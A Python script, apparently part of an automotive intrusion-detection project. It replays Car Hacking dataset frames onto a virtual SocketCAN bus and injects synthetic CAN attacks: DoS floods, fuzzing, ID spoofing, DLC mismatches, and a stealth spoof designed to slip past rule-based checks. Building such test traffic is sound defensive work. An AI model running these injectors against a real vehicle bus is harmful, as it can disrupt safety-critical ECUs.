"""
Replay CAN traffic or inject synthetic attacks onto a Linux SocketCAN bus (vcan0).

Usage on Linux VM:
    python scripts/replay_vcan.py --mode sample --speed 1.0
    python scripts/replay_vcan.py --mode attack --attack dos --duration 10
    python scripts/replay_vcan.py --mode attack --attack all --duration 15
"""

import argparse
from pathlib import Path
import random
import sys
import time

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from src.data_loader import load_car_hacking_dir, load_car_hacking_sample
from src.rule_engine.rules import parse_data_bytes


def _import_can():
    try:
        import can  # type: ignore
        return can
    except ImportError as exc:
        raise ImportError(
            "python-can is required. Install it with: pip install python-can"
        ) from exc


def replay_csv(channel: str, interface: str, use_real: bool, speed: float, max_frames: int) -> None:
    can = _import_can()
    df = load_car_hacking_dir() if use_real else load_car_hacking_sample()
    df = df.sort_values("timestamp").reset_index(drop=True)
    if max_frames > 0:
        df = df.iloc[:max_frames]

    print(f"[REPLAY] Sending {len(df):,} frames to {channel} at {speed:.2f}x speed...")
    prev_ts = None

    with can.interface.Bus(channel=channel, interface=interface) as bus:
        for row in df.itertuples(index=False):
            ts = float(row.timestamp)
            if prev_ts is not None and speed > 0:
                delay = (ts - prev_ts) / speed
                if delay > 0:
                    time.sleep(min(delay, 0.2))
            prev_ts = ts

            arb_id = int(str(row.can_id).strip(), 16)
            dlc = int(row.dlc)
            raw_bytes = [getattr(row, f"data{i}", None) for i in range(8)]
            data = parse_data_bytes(raw_bytes, dlc=dlc)

            msg = can.Message(
                arbitration_id=arb_id,
                is_extended_id=arb_id > 0x7FF,
                data=data,
            )
            bus.send(msg)

    print("[REPLAY] Finished sending CSV frames.")


def run_attack_demo(channel: str, interface: str, attack: str, duration: float) -> None:
    """
    Emit realistic background ECU frames (~50 Hz total across sample IDs)
    and inject selected attack patterns onto vcan0.
    """
    can = _import_can()
    normal_ids = [0x018F, 0x0260, 0x02A0, 0x0316, 0x0329, 0x04B1, 0x0545, 0x05A2]

    if attack == "normal":
        print(f"[NORMAL-TRAFFIC] Sending clean background CAN frames on {channel} for {duration:.1f}s...")
    else:
        print(
            f"[ATTACK-DEMO] Sending normal traffic + attack='{attack}' "
            f"on {channel} for {duration:.1f}s..."
        )

    start = time.time()
    step = 0

    with can.interface.Bus(channel=channel, interface=interface) as bus:
        while time.time() - start < duration:
            elapsed = time.time() - start

            # Background normal periodic frame every ~10ms
            bg_id = normal_ids[step % len(normal_ids)]
            bg_data = [(step + i) & 0xFF for i in range(8)]
            bus.send(can.Message(arbitration_id=bg_id, data=bg_data, is_extended_id=False))

            # Attack injection phase after 2s warm-up (skipped when attack == 'normal')
            if attack != "normal" and elapsed >= 2.0:
                if attack in ("dos", "all") and (attack == "dos" or 2.0 <= elapsed < 6.0):
                    # High-priority ID 0x0000 flood
                    for _ in range(10):
                        bus.send(can.Message(arbitration_id=0x0000, data=[0] * 8, is_extended_id=False))

                if attack in ("fuzzy", "all") and (attack == "fuzzy" or 6.0 <= elapsed < 10.0):
                    # Random unregistered CAN IDs and random bytes
                    rand_id = random.randint(0x0600, 0x07FF)
                    rand_data = [random.randint(0, 255) for _ in range(8)]
                    bus.send(can.Message(arbitration_id=rand_id, data=rand_data, is_extended_id=False))

                if attack in ("spoof", "all") and (attack == "spoof" or 10.0 <= elapsed < 13.0):
                    # Rapid spoofing burst on legitimate ID 0x0316
                    for _ in range(4):
                        bus.send(
                            can.Message(
                                arbitration_id=0x0316,
                                data=[0xFF, 0xFF, 0x10, 0x20, 0x30, 0x40, 0x50, 0x60],
                                is_extended_id=False,
                            )
                        )

                if attack in ("id_dlc", "all") and (attack == "id_dlc" or elapsed >= 13.0):
                    # Valid ID 0x0316 with mismatched DLC=2 (normally DLC=8)
                    bus.send(can.Message(arbitration_id=0x0316, data=[0xAA, 0xBB], is_extended_id=False))

                if attack == "stealth_spoof":
                    # Stealthy payload spoofing on known ID 0x0316 with valid DLC=8 and normal cadence
                    # Designed to pass Stage-1 timing/ID/DLC rules and exercise Stage-2 ML/DL detection.
                    if step % 2 == 0:
                        bus.send(
                            can.Message(
                                arbitration_id=0x0316,
                                data=[0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0xFF, 0xFF],
                                is_extended_id=False,
                            )
                        )

            step += 1
            time.sleep(0.01)

    print("[ATTACK-DEMO] Finished.")


def main():
    parser = argparse.ArgumentParser(description="Replay CAN CSV or attack patterns onto SocketCAN")
    parser.add_argument("--channel", default="vcan0", help="SocketCAN interface (default: vcan0)")
    parser.add_argument("--interface", default="socketcan", help="python-can backend (default: socketcan)")
    parser.add_argument("--mode", choices=["sample", "real", "normal", "attack"], default="sample")
    parser.add_argument("--speed", type=float, default=1.0, help="Replay speed multiplier (CSV mode)")
    parser.add_argument("--max-frames", type=int, default=0, help="Max CSV frames to send (0 = all)")
    parser.add_argument(
        "--attack",
        choices=["dos", "fuzzy", "spoof", "id_dlc", "stealth_spoof", "all"],
        default="all",
        help="Attack pattern to inject in --mode attack",
    )
    parser.add_argument("--duration", type=float, default=15.0, help="Duration in seconds (normal/attack mode)")
    args = parser.parse_args()

    if args.mode in ("sample", "real"):
        replay_csv(
            channel=args.channel,
            interface=args.interface,
            use_real=(args.mode == "real"),
            speed=args.speed,
            max_frames=args.max_frames,
        )
    elif args.mode == "normal":
        run_attack_demo(
            channel=args.channel,
            interface=args.interface,
            attack="normal",
            duration=args.duration,
        )
    else:
        run_attack_demo(
            channel=args.channel,
            interface=args.interface,
            attack=args.attack,
            duration=args.duration,
        )


if __name__ == "__main__":
    main()
